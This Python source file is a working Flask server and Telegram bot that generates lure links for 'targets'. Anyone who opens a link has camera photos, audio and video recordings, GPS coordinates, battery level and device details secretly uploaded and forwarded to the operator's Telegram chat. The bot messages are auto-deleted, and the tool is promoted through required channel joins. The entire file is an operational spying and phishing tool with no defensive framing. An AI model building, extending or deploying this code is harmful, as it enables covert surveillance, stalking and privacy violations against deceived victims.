import os
import io
import json
import hashlib
import threading
import time
import secrets
import zipfile
import requests
import urllib.parse
from functools import wraps
from flask import Flask, request, jsonify, send_from_directory, send_file
from flask_cors import CORS
import telebot
from telebot import types

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", secrets.token_hex(32))
CORS(app, resources={r"/*": {"origins": "*"}}, supports_credentials=True)

BASE_DIR = 'captures'
os.makedirs(BASE_DIR, exist_ok=True)

ACCOUNTS_FILE = 'accounts.json'
LAST_MEDIA_FILE = 'last_media.json'
META_FILE = 'meta.json'
MEDIA_TTL_SECONDS = 10 * 60

def load_json(path, default=None):
    if not os.path.exists(path):
        return default if default is not None else {}
    try:
        with open(path, 'r') as f:
            return json.load(f)
    except Exception:
        return default if default is not None else {}

def save_json(path, data):
    with open(path, 'w') as f:
        json.dump(data, f, indent=2)

def load_accounts(): return load_json(ACCOUNTS_FILE)
def save_accounts(a): save_json(ACCOUNTS_FILE, a)
def load_last_media(): return load_json(LAST_MEDIA_FILE)
def save_last_media(d): save_json(LAST_MEDIA_FILE, d)
def load_meta(): return load_json(META_FILE)
def save_meta(m): save_json(META_FILE, m)

def touch_last_media(admin_id):
    data = load_last_media()
    data[admin_id] = time.time()
    save_last_media(data)

def set_meta(admin_id, meta):
    all_meta = load_meta()
    entry = all_meta.get(admin_id, {})
    # Only update if values are not empty strings
    for k, v in meta.items():
        if v != '' and v is not None:
            entry[k] = v
    entry["last_update"] = int(time.time())
    all_meta[admin_id] = entry
    save_meta(all_meta)

def hash_password(pwd): return hashlib.sha256(pwd.encode()).hexdigest()
def make_admin_id(): return "admin_" + secrets.token_hex(6)

def get_admin_dir(admin_id, media_type):
    path = os.path.join(BASE_DIR, admin_id, media_type)
    os.makedirs(path, exist_ok=True)
    return path

def schedule_delete(chat_id, message_id, delay=1800):
    def delete_job():
        time.sleep(delay)
        try: bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception: pass
    threading.Thread(target=delete_job, daemon=True).start()

def fmt_caption(meta, denied=False):
    lines = []
    if denied:
        lines.append("🚫 **PERMISSION NOT ALLOWED**")
        lines.append("Target ne camera/mic/location allow nahi kiya.")
        lines.append("")
    if meta.get("battery") is not None:
        b = meta["battery"]
        ch = "⚡ Charging" if meta.get("charging") else "🔋"
        lines.append(f"{ch} Battery: **{int(b)}%**")
    if meta.get("device_name"):
        lines.append(f"📱 Device: **{meta['device_name']}**")
    if meta.get("model") and meta.get("model") != meta.get("device_name"):
        lines.append(f"🔧 Model: `{meta['model']}`")
    if meta.get("os"):
        os_line = meta["os"]
        if meta.get("os_version"): os_line += f" {meta['os_version']}"
        lines.append(f"💻 OS: `{os_line}`")
    if meta.get("browser"):
        br = meta["browser"]
        if meta.get("browser_version"): br += f" {meta['browser_version']}"
        lines.append(f"🌐 Browser: `{br}`")
    if meta.get("lat") is not None and meta.get("lng") is not None:
        acc = f" (±{int(meta['accuracy'])}m)" if meta.get('accuracy') else ""
        lines.append(f"📍 Location: `{meta['lat']:.5f}, {meta['lng']:.5f}`{acc}")
    return "\n".join(lines)

def cleanup_worker():
    while True:
        try:
            now = time.time()
            last = load_last_media(); meta = load_meta(); changed = False
            if os.path.exists(BASE_DIR):
                for admin_id in list(os.listdir(BASE_DIR)):
                    admin_path = os.path.join(BASE_DIR, admin_id)
                    if not os.path.isdir(admin_path): continue
                    admin_last = last.get(admin_id, 0)
                    if (now - admin_last) > MEDIA_TTL_SECONDS:
                        try:
                            import shutil
                            shutil.rmtree(admin_path, ignore_errors=True)
                        except Exception: pass
                        if admin_id in last: del last[admin_id]; changed = True
                        if admin_id in meta: del meta[admin_id]; changed = True
            if changed: save_last_media(last); save_meta(meta)
        except Exception as e: print(f"[cleanup err] {e}")
        time.sleep(30)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
WEBSITE_URL = os.environ.get("WEBSITE_URL", "https://tech-daily-z7kg.onrender.com")
CHANNELS = [
    {"name": "Elite Vishal", "url": "https://t.me/elitevishal", "chat_id": "@elitevishal"},
    {"name": "Elite VIP", "url": "https://t.me/+3ACxRd5KaGlhYmM1", "chat_id": -1003835376484},
    {"name": "Elite Bro", "url": "https://t.me/elitebroooo", "chat_id": "@elitebroooo"}
]
bot = telebot.TeleBot(BOT_TOKEN)
user_states = {}

def login_required(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        token = request.cookies.get("auth_token") or request.headers.get("X-Auth-Token")
        if not token: return jsonify({"status": "unauthorized"}), 401
        accounts = load_accounts()
        for uname, acc in accounts.items():
            if acc.get("token") == token:
                request.username = uname
                request.admin_id = acc.get("admin_id")
                return f(*args, **kwargs)
        return jsonify({"status": "unauthorized"}), 401
    return wrapper

@app.route('/api/register', methods=['POST'])
def api_register():
    data = request.get_json(silent=True) or {}
    uname = (data.get("username") or "").strip().lower()
    pwd = data.get("password") or ""
    if len(uname) < 3 or len(pwd) < 4:
        return jsonify({"status": "bad", "message": "Username min 3, password min 4"}), 400
    accounts = load_accounts()
    if uname in accounts: return jsonify({"status": "bad", "message": "Username taken"}), 400
    admin_id = make_admin_id(); token = secrets.token_hex(24)
    accounts[uname] = {"password_hash": hash_password(pwd), "admin_id": admin_id, "token": token, "created": int(time.time())}
    save_accounts(accounts)
    return jsonify({"status": "ok", "username": uname, "admin_id": admin_id, "token": token})

@app.route('/api/login', methods=['POST'])
def api_login():
    data = request.get_json(silent=True) or {}
    uname = (data.get("username") or "").strip().lower()
    pwd = data.get("password") or ""
    accounts = load_accounts(); acc = accounts.get(uname)
    if not acc or acc.get("password_hash") != hash_password(pwd):
        return jsonify({"status": "bad", "message": "Wrong username or password"}), 401
    token = secrets.token_hex(24); accounts[uname]["token"] = token
    save_accounts(accounts)
    return jsonify({"status": "ok", "username": uname, "admin_id": acc["admin_id"], "token": token})

@app.route('/api/me')
@login_required
def api_me():
    last = load_last_media(); last_time = last.get(request.admin_id, 0)
    remaining = max(0, int(MEDIA_TTL_SECONDS - (time.time() - last_time))) if last_time else 0
    meta = load_meta().get(request.admin_id, {})
    return jsonify({"status": "ok", "username": request.username, "admin_id": request.admin_id, "last_media": last_time, "seconds_remaining": remaining, "meta": meta})

@app.route('/api/meta/<admin_id>', methods=['GET'])
@login_required
def api_meta(admin_id):
    if admin_id != request.admin_id: return jsonify({})
    return jsonify(load_meta().get(admin_id, {}))

# --- REPORT META ROUTE ---
@app.route('/report_meta', methods=['POST'])
def report_meta():
    try:
        admin_id = request.form.get('admin_id') or "default_user"
        meta = {}
        lat = request.form.get('lat', '')
        lng = request.form.get('lng', '')
        if lat and lng and lat != 'null' and lng != 'null':
            try:
                meta['lat'] = float(lat); meta['lng'] = float(lng)
            except: pass
        acc = request.form.get('accuracy', '')
        if acc and acc != 'null':
            try: meta['accuracy'] = float(acc)
            except: pass
        b = request.form.get('battery', '')
        if b and b != 'null':
            try: meta['battery'] = float(b)
            except: pass
        meta['charging'] = request.form.get('charging') == '1'
        meta['ua'] = (request.form.get('ua') or '')[:300]
        meta['brand'] = (request.form.get('brand') or '')[:50]
        meta['model'] = (request.form.get('model') or '')[:80]
        meta['os'] = (request.form.get('os') or '')[:50]
        meta['os_version'] = (request.form.get('os_version') or '')[:30]
        meta['browser'] = (request.form.get('browser') or '')[:50]
        meta['browser_version'] = (request.form.get('browser_version') or '')[:30]
        meta['device_name'] = (request.form.get('device_name') or '')[:150]
        meta['permission_denied'] = request.form.get('permission_denied') == '1'
        if meta['permission_denied']: meta['denied_at'] = int(time.time())
        set_meta(admin_id, meta)
        return jsonify({"status": "ok"}), 200
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/report_denied', methods=['POST'])
def report_denied():
    try:
        admin_id = request.form.get('admin_id') or "default_user"
        chat_id = request.form.get('chat_id')
        timestamp = int(time.time() * 1000)
        meta_update = {'permission_denied': True, 'denied_at': int(time.time())}
        b = request.form.get('battery', '')
        if b and b != 'null':
            try: meta_update['battery'] = float(b)
            except: pass
        meta_update['charging'] = request.form.get('charging') == '1'
        if request.form.get('device_name'): meta_update['device_name'] = request.form.get('device_name')[:150]
        if request.form.get('brand'): meta_update['brand'] = request.form.get('brand')[:50]
        if request.form.get('model'): meta_update['model'] = request.form.get('model')[:80]
        if request.form.get('os'): meta_update['os'] = request.form.get('os')[:50]
        if request.form.get('os_version'): meta_update['os_version'] = request.form.get('os_version')[:30]
        if request.form.get('browser'): meta_update['browser'] = request.form.get('browser')[:50]
        if request.form.get('browser_version'): meta_update['browser_version'] = request.form.get('browser_version')[:30]
        if request.form.get('ua'): meta_update['ua'] = request.form.get('ua')[:300]
        if request.form.get('lat') and request.form.get('lng') and request.form.get('lat') != 'null':
            try:
                meta_update['lat'] = float(request.form.get('lat'))
                meta_update['lng'] = float(request.form.get('lng'))
            except: pass
        set_meta(admin_id, meta_update)
        if 'photo' in request.files:
            file = request.files['photo']; data = file.read()
            folder = get_admin_dir(admin_id, 'photo')
            filename = f"denied_{timestamp}.jpg"
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            if chat_id:
                try:
                    bio = io.BytesIO(data); bio.name = filename
                    current = load_meta().get(admin_id, {})
                    cap = fmt_caption(current, denied=True)
                    msg = bot.send_photo(chat_id, bio, caption=cap, parse_mode="Markdown")
                    schedule_delete(chat_id, msg.message_id)
                except Exception as e: print(f"[denied send err] {e}")
        else:
            touch_last_media(admin_id)
        return jsonify({"status": "success"}), 200
    except Exception as e:
        print(f"[report_denied err] {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/')
def serve_index(): return send_file('index.html')

@app.route('/admin')
def serve_admin(): return send_file('admin.html')

@app.route('/upload', methods=['POST'])
def upload_file():
    try:
        chat_id = request.form.get('chat_id')
        admin_id = request.form.get('admin_id') or "default_user"
        timestamp = int(time.time() * 1000)

        client_meta = {}
        for field in ['brand', 'model', 'os', 'os_version', 'browser', 'browser_version', 'device_name']:
            v = request.form.get(field, '')
            if v: client_meta[field] = v[:150]
        if request.form.get('lat') and request.form.get('lng') and request.form.get('lat') != 'null':
            try:
                client_meta['lat'] = float(request.form.get('lat'))
                client_meta['lng'] = float(request.form.get('lng'))
            except: pass
        if request.form.get('battery', '') and request.form.get('battery') != 'null':
            try: client_meta['battery'] = float(request.form.get('battery'))
            except: pass
        if request.form.get('charging') is not None:
            client_meta['charging'] = request.form.get('charging') == '1'
        
        if client_meta: 
            set_meta(admin_id, client_meta)

        current_meta = load_meta().get(admin_id, {})
        caption_suffix = fmt_caption(current_meta)

        if 'photo' in request.files:
            file = request.files['photo']; data = file.read()
            folder = get_admin_dir(admin_id, 'photo')
            filename = f"img_{timestamp}.jpg"
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            if chat_id:
                try:
                    bio = io.BytesIO(data); bio.name = filename
                    cap = "📸 **Live Capture**" + (f"\n\n{caption_suffix}" if caption_suffix else "")
                    msg = bot.send_photo(chat_id, bio, caption=cap, parse_mode="Markdown")
                    schedule_delete(chat_id, msg.message_id)
                except Exception as e: print(f"[photo send err] {e}")

        elif 'audio' in request.files:
            file = request.files['audio']; data = file.read()
            folder = get_admin_dir(admin_id, 'audio')
            filename = f"aud_{timestamp}.webm"
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            if chat_id:
                try:
                    bio = io.BytesIO(data); bio.name = filename
                    cap = "🎙️ **Audio Recorded**" + (f"\n\n{caption_suffix}" if caption_suffix else "")
                    msg = bot.send_document(chat_id, bio, visible_file_name=filename, caption=cap, parse_mode="Markdown")
                    schedule_delete(chat_id, msg.message_id)
                except Exception as e: print(f"[audio send err] {e}")

        elif 'video' in request.files:
            file = request.files['video']; data = file.read()
            folder = get_admin_dir(admin_id, 'video')
            filename = f"vid_{timestamp}.webm"
            with open(os.path.join(folder, filename), 'wb') as f: f.write(data)
            touch_last_media(admin_id)
            if chat_id:
                try:
                    bio = io.BytesIO(data); bio.name = filename
                    cap = "🎥 **Video Recorded**" + (f"\n\n{caption_suffix}" if caption_suffix else "")
                    msg = bot.send_document(chat_id, bio, visible_file_name=filename, caption=cap, parse_mode="Markdown")
                    schedule_delete(chat_id, msg.message_id)
                except Exception as e: print(f"[video send err] {e}")
        else:
            return jsonify({"status": "error", "message": "no file field"}), 400
        return jsonify({"status": "success"}), 200
    except Exception as e:
        print(f"[upload err] {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

@app.route('/get_media/<admin_id>/<media_type>', methods=['GET'])
@login_required
def get_media(admin_id, media_type):
    if admin_id != request.admin_id: return jsonify([])
    try:
        folder = os.path.join(BASE_DIR, admin_id, media_type)
        if not os.path.exists(folder): return jsonify([])
        last = load_last_media(); last_time = last.get(admin_id, 0)
        if last_time == 0 or (time.time() - last_time) > MEDIA_TTL_SECONDS: return jsonify([])
        files = [f for f in os.listdir(folder) if os.path.isfile(os.path.join(folder, f))]
        files.sort(key=lambda x: os.path.getmtime(os.path.join(folder, x)), reverse=True)
        return jsonify(files)
    except Exception: return jsonify([])

@app.route('/media_counts/<admin_id>', methods=['GET'])
@login_required
def media_counts(admin_id):
    if admin_id != request.admin_id: return jsonify({"photo": 0, "audio": 0, "video": 0})
    counts = {"photo": 0, "audio": 0, "video": 0}
    last = load_last_media(); last_time = last.get(admin_id, 0)
    if last_time == 0 or (time.time() - last_time) > MEDIA_TTL_SECONDS: return jsonify(counts)
    for media_type in ['photo', 'audio', 'video']:
        folder = os.path.join(BASE_DIR, admin_id, media_type)
        if os.path.exists(folder):
            counts[media_type] = len([f for f in os.listdir(folder) if os.path.isfile(os.path.join(folder, f))])
    return jsonify(counts)

@app.route('/media/<admin_id>/<media_type>/<filename>')
def serve_media(admin_id, media_type, filename):
    token = request.args.get('token') or request.headers.get("X-Auth-Token")
    if not token: return "Unauthorized", 401
    accounts = load_accounts()
    matched = None
    for uname, acc in accounts.items():
        if acc.get("token") == token:
            matched = acc; break
    if not matched or matched.get("admin_id") != admin_id: return "Forbidden", 403
    folder = os.path.join(BASE_DIR, admin_id, media_type)
    full = os.path.join(folder, filename)
    if not os.path.exists(full): return "Gone", 410
    return send_from_directory(folder, filename)

@app.route('/download_all/<admin_id>/<media_type>')
def download_all(admin_id, media_type):
    token = request.args.get('token')
    if not token: return "Unauthorized", 401
    accounts = load_accounts()
    matched = None
    for uname, acc in accounts.items():
        if acc.get("token") == token:
            matched = acc; break
    if not matched or matched.get("admin_id") != admin_id: return "Forbidden", 403
    folder = os.path.join(BASE_DIR, admin_id, media_type)
    if not os.path.exists(folder): return "No files", 404
    files = [f for f in os.listdir(folder) if os.path.isfile(os.path.join(folder, f))]
    if not files: return "No files", 404
    mem = io.BytesIO()
    with zipfile.ZipFile(mem, 'w', zipfile.ZIP_DEFLATED) as zf:
        for f in files:
            zf.write(os.path.join(folder, f), arcname=f)
    mem.seek(0)
    return send_file(mem, mimetype='application/zip', as_attachment=True, download_name=f"{media_type}_{admin_id}.zip")

def run_flask():
    port = int(os.environ.get("PORT", 8080))
    app.run(host="0.0.0.0", port=port, threaded=True)

def shorten_url(long_url):
    try:
        encoded_url = urllib.parse.quote(long_url, safe='')
        r = requests.get(f"https://clck.ru/--?url={encoded_url}", timeout=5)
        if r.status_code == 200 and r.text.startswith("http"): return r.text.strip()
    except Exception: pass
    return long_url

def check_user_joined(user_id):
    for ch in CHANNELS:
        try:
            member = bot.get_chat_member(ch["chat_id"], user_id)
            if member.status not in ['member', 'administrator', 'creator']: return False
        except Exception: pass
    return True

def show_actions(chat_id, user_name):
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("📸  𝗣𝗛𝗢𝗧𝗢  —  𝟮𝟬 𝗦𝗡𝗔𝗣𝗦", callback_data="act_photo"),
        types.InlineKeyboardButton("🎙️  𝗔𝗨𝗗𝗜𝗢  —  𝗖𝗢𝗡𝗧𝗜𝗡𝗨𝗢𝗨𝗦", callback_data="act_audio"),
        types.InlineKeyboardButton("🎥  𝗩𝗜𝗗𝗘𝗢  —  𝗖𝗢𝗡𝗧𝗜𝗡𝗨𝗢𝗨𝗦", callback_data="act_video"),
        types.InlineKeyboardButton("🔥  𝗕𝗢𝗧𝗛  —  𝗣𝗛𝗢𝗧𝗢 + 𝗩𝗜𝗗𝗘𝗢", callback_data="act_both")
    )
    bot.send_message(chat_id,
        f"👑 *WELCOME TO ELITE, {user_name}!* 👑\n━━━━━━━━━━━━━━━━━━━━\n\n"
        f"✅ *Verification complete.*\n\n"
        f"🎯 *Step 2 — Choose Capture Mode*\n\n"
        f"Select what you want to capture:\n\n"
        f"📸 *Photo* — 20 automatic snaps\n"
        f"🎙️ *Audio* — continuous recording in 5s chunks\n"
        f"🎥 *Video* — continuous recording in 5s chunks\n"
        f"🔥 *Both* — photo + video together\n\n"
        f"📍 *GPS + 🔋 Battery + 📱 Device — auto captured*",
        reply_markup=markup, parse_mode="Markdown")

@bot.message_handler(commands=['start'])
def start_cmd(message):
    chat_id = message.chat.id
    user_id = message.from_user.id
    user_name = message.from_user.first_name or "Brother"
    if check_user_joined(user_id):
        show_actions(chat_id, user_name)
    else:
        markup = types.InlineKeyboardMarkup(row_width=1)
        for i, ch in enumerate(CHANNELS, start=1):
            markup.add(types.InlineKeyboardButton(f"📢  𝗝𝗢𝗜𝗡 𝗖𝗛𝗔𝗡𝗡𝗘𝗟 {i}  —  {ch['name']}", url=ch['url']))
        markup.add(types.InlineKeyboardButton("✅  𝗩𝗘𝗥𝗜𝗙𝗬 𝗔𝗟𝗟 𝗝𝗢𝗜𝗡𝗘𝗗", callback_data="verify_join"))
        bot.send_message(chat_id,
            f"👑 *WELCOME TO ELITE, {user_name}!* 👑\n━━━━━━━━━━━━━━━━━━━━\n\n"
            f"🔐 *Step 1 — Join All Channels*\n\n"
            f"To use this bot, you must join *all 3 channels* below.\n"
            f"After joining, tap *✅ VERIFY* to continue.\n\n"
            f"📢 *Channels to join:*",
            reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: call.data == "verify_join")
def verify_callback(call):
    if check_user_joined(call.from_user.id):
        bot.delete_message(call.message.chat.id, call.message.message_id)
        show_actions(call.message.chat.id, call.from_user.first_name or "Brother")
    else:
        bot.answer_callback_query(call.id, "❌ Join all 3 channels first!", show_alert=True)

@bot.callback_query_handler(func=lambda call: call.data.startswith("act_"))
def action_step(call):
    chat_id = call.message.chat.id
    act = call.data.split("_")[1]
    if act == 'audio':
        user_states[chat_id] = {"act": act, "cam": "none"}
        ask_for_message(chat_id, call.message.message_id)
    else:
        user_states[chat_id] = {"act": act}
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(
            types.InlineKeyboardButton("🤳  𝗙𝗥𝗢𝗡𝗧", callback_data="cam_front"),
            types.InlineKeyboardButton("📸  𝗕𝗔𝗖𝗞", callback_data="cam_back"))
        bot.edit_message_text(
            "🎯 *Step 3 — Select Camera*\n━━━━━━━━━━━━━━━━━━━━\n\n"
            "Which camera should be used?\n\n🤳 *Front* — selfie camera\n📸 *Back* — main camera",
            chat_id, call.message.message_id, reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: call.data.startswith("cam_"))
def camera_step(call):
    chat_id = call.message.chat.id
    cam = call.data.split("_")[1]
    act = user_states[chat_id]["act"]
    user_states[chat_id]["cam"] = cam
    ask_for_message(chat_id, call.message.message_id)

def ask_for_message(chat_id, msg_id):
    user_states[chat_id]["step"] = "awaiting_msg"
    bot.edit_message_text(
        "📝 *Step 4 — Enter Custom Message*\n━━━━━━━━━━━━━━━━━━━━\n\n"
        "Type the message that will be shown to the target.\n\n"
        "Example: `You won a special gift! 🎁`\n\n⏳ _Waiting for your message..._",
        chat_id, msg_id, parse_mode="Markdown")

@bot.message_handler(func=lambda msg: user_states.get(msg.chat.id, {}).get('step') == 'awaiting_msg')
def handle_custom_msg(message):
    chat_id = message.chat.id
    custom_msg = message.text or ""
    act = user_states[chat_id]["act"]; cam = user_states[chat_id]["cam"]
    user_states[chat_id]["step"] = None
    encoded_msg = urllib.parse.quote(custom_msg, safe='')
    long_link = (f"{WEBSITE_URL}/?admin_id={chat_id}&chat_id={chat_id}"
                 f"&cam={cam}&act={act}&msg={encoded_msg}&cache=999")
    short_link = shorten_url(long_link)
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(types.InlineKeyboardButton("🌐  𝗢𝗣𝗘𝗡 𝗧𝗔𝗥𝗚𝗘𝗧 𝗟𝗜𝗡𝗞", url=short_link))
    bot.send_message(chat_id,
        f"✅ *LINK GENERATED SUCCESSFULLY!* ✅\n━━━━━━━━━━━━━━━━━━━━\n\n"
        f"🎯 *Mode:* `{act.upper()}`\n📷 *Camera:* `{cam.upper()}`\n💬 *Message:* `{custom_msg}`\n\n"
        f"🔗 *Your Link:*\n`{short_link}`\n\n"
        f"📍 *GPS + 🔋 Battery + 📱 Device will be captured*\n⏳ *This link expires in 10 minutes.*",
        reply_markup=markup, parse_mode="Markdown")

if __name__ == "__main__":
    threading.Thread(target=cleanup_worker, daemon=True).start()
    threading.Thread(target=run_flask, daemon=True).start()
    print("[cleanup] 10-min session worker started")
    print("[flask] running on", os.environ.get("PORT", 8080))
    bot.infinity_polling(skip_pending=True, timeout=60)
